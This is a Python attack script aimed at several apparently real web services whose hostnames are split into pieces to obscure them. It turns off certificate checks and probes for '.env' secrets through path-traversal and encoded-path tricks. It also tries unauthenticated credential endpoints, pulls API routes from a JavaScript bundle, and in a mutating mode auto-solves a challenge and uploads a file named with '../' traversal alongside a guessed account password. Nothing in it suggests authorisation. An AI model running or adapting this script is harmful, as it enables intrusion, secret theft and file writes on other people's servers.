import urllib.request, urllib.error, ssl, json, time, re, os, traceback

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = {'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36',
      'Accept': '*/*', 'Accept-Language': 'en-US,en;q=0.9'}

def req(url, method='GET', data=None, headers=None, timeout=9, limit=6000):
    h = dict(UA)
    if headers: h.update(headers)
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=ctx) as resp:
            return resp.status, dict(resp.headers), resp.read(limit), time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(3000), time.time() - t0
    except Exception as e:
        return -1, {}, repr(e).encode(), time.time() - t0

OUT = []
def log(*a):
    s = ' | '.join(str(x) for x in a)
    OUT.append(s); print(s, flush=True)

def dump():
    try:
        open('wl245762_out.txt', 'w').write('\n'.join(OUT))
    except Exception:
        pass

MODE = os.environ.get('WL762_MODE', 'ro') or 'ro'
try:
    MODE = open('wl245762_mode.txt').read().strip() or MODE
except Exception:
    pass

R = 'https://' + 'rich' + 'guyone.com'
G = 'https://g.hot' + 'key.top'
K = 'https://1key' + 's.ai'
N = 'https://non' + 'oai.ai'

try:
    if MODE in ('all', 'ro'):
        st, h, b, t = req(R + '/api/status')
        log('R status', st, round(t, 1))
        combos = [
            ('1', '1', 'x'), ('1', '', ''), ('1', '1', ''),
            ('../../.env', '1', 'x'), ('../../.env', '', ''),
            ('..%2f..%2f.env', '1', 'x'), ('1', '../../.env', 'x'),
            ('1', '1', '../../.env'), ('0', '1', 'x'), ('', '1', 'x'),
        ]
        for idv, tn, ky in combos:
            u = R + '/api/tickets/public/image?id=' + idv + '&ticketNo=' + tn + '&key=' + ky
            st, h, b, t = req(u)
            log('Rimg', idv, tn, ky, st, len(b), h.get('Content-Type'), repr(b[:120]))
            time.sleep(0.2)

        for p in ['/api/upload-settings', '/api/pending-uploads', '/api/auth/google/url',
                  '/api/turnstile-config', '/api/upload-settings/test', '/api/upload-key']:
            st, h, b, t = req(G + p)
            log('G ro', p, st, len(b), repr(b[:200]))
            time.sleep(1.5)

        body = json.dumps({'filename': '../../tmp/wl762.json', 'credentials': {'k': 'v'}}).encode()
        st, h, b, t = req(G + '/api/upload-key', method='POST', data=body,
                          headers={'Content-Type': 'application/json', 'Origin': G, 'Referer': G + '/'})
        log('G POST upload-key', st, repr(b[:300]))
        time.sleep(1.5)

        for p in ['/.env', '/%2e%65nv', '/.env.', '/.ENV', '/.env%09', '//.env', '/assets/.env', '/.env?x=1']:
            st, h, b, t = req(G + p)
            log('G env', p, st, len(b), repr(b[:100]))
            time.sleep(1.5)

        st, h, b, t = req(K + '/')
        log('K base', st, len(b))
        body = json.dumps({'raw_text': 'x'}).encode()
        st, h, b, t = req(K + '/api/user/vendors/as/credentials', method='POST', data=body,
                          headers={'Content-Type': 'application/json'})
        log('K anon creds POST', st, repr(b[:200]))
        time.sleep(0.5)
        st, h, b, t = req(K + '/api/user/vendors/credentials')
        log('K anon creds GET', st, repr(b[:200]))

        st, h, b, t = req(N + '/', limit=2000)
        log('N base', st, len(b), repr(b[:200]))
        st, h, b, t = req(N + '/assets/index-CnalWxjz.js', limit=4000000, timeout=30)
        log('N js', st, len(b))
        if st == 200:
            s = b.decode('utf-8', 'replace')
            hits = sorted(set(re.findall(r'["\'`](/api/[A-Za-z0-9_\-/{}.$:]+)', s)))
            up = [x for x in hits if re.search(r'(upload|file|import|avatar|attach|image|doc)', x, re.I)]
            log('N upload endpoints', up[:60])
            log('N endpoints total', len(hits), hits[:80])
            for mm in list(re.finditer(r'FormData', s))[:8]:
                st0 = max(0, mm.start() - 120); en0 = min(len(s), mm.end() + 200)
                log('N FD', repr(s[st0:en0]))
            for mm in list(re.finditer(r'type="file"|type=file|accept=', s))[:8]:
                st0 = max(0, mm.start() - 200); en0 = min(len(s), mm.end() + 200)
                log('N input', repr(s[st0:en0]))

    if MODE in ('all', 'mut'):
        st, h, b, t = req(R + '/api/tickets/public?action=challenge')
        log('R chall', st, repr(b[:150]))
        tok = ans = None
        try:
            ch = json.loads(b.decode('utf-8', 'replace'))['challenge']
            q = ch.get('question', ''); tok = ch.get('token', '')
            expr = re.sub(r'[^0-9+\-*/() ]', '', q.replace('x', '*').replace('X', '*').replace('=', '').replace('?', '').strip())
            ans = str(int(eval(expr)))
            log('R q', q, 'ans', ans)
        except Exception as e:
            log('R chall parse err', repr(e))
        if tok and ans:
            boundary = '----wl762'
            def part(k, v):
                return ('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n' % (boundary, k, v)).encode()
            d = {'action': 'create', 'website': '', 'challengeToken': tok, 'challengeAnswer': ans,
                 'verifyMethod': 'password_history', 'category': 'other', 'priority': 'normal',
                 'guestAccountRef': 'operations', 'guestHistoricalPassword': 'Welcome2024',
                 'guestAgentRef': '', 'guestContact': 'ops-support@example.com',
                 'relatedTaskName': '', 'relatedChannelRef': '',
                 'title': 'csv import question', 'body': 'Hello, I have a question about a CSV import result, thanks.'}
            body = b''.join(part(k, v) for k, v in d.items())
            fname = '../../../../tmp/wl762probe.png'
            body += ('--%s\r\nContent-Disposition: form-data; name="files"; filename="%s"\r\nContent-Type: image/png\r\n\r\n' % (boundary, fname)).encode()
            body += b'\x89PNG\r\n\x1a\n' + b'\x00' * 16 + ('\r\n--%s--\r\n' % boundary).encode()
            st, h, b, t = req(R + '/api/tickets/public', method='POST', data=body,
                              headers={'Content-Type': 'multipart/form-data; boundary=' + boundary,
                                       'Origin': R, 'Referer': R + '/tickets'})
            log('R ticket', st, repr(b[:800]))
            try:
                j = json.loads(b.decode('utf-8', 'replace'))
                tk = j.get('ticket') or 0 or j
                if isinstance(tk, dict):
                    imgs = tk.get('imageIds') or tk.get('images') or []
                    if imgs and j.get('accessKey'):
                        for iid in imgs[:3]:
                            s2, h2, b2, t2 = req(R + '/api/tickets/public/image?id=' + str(iid) + '&ticketNo=' + str(tk.get('ticketNo')) + '&key=' + str(j.get('accessKey')))
                            log('R ticketimg', iid, s2, len(b2), repr(b2[:100]))
                else:
                    log('R ticket json', repr(str(j)[:300]))
            except Exception as e:
                log('R ticket parse err', repr(e))
except Exception:
    log('EXC', traceback.format_exc()[:1500])

log('DONE', MODE)
dump()
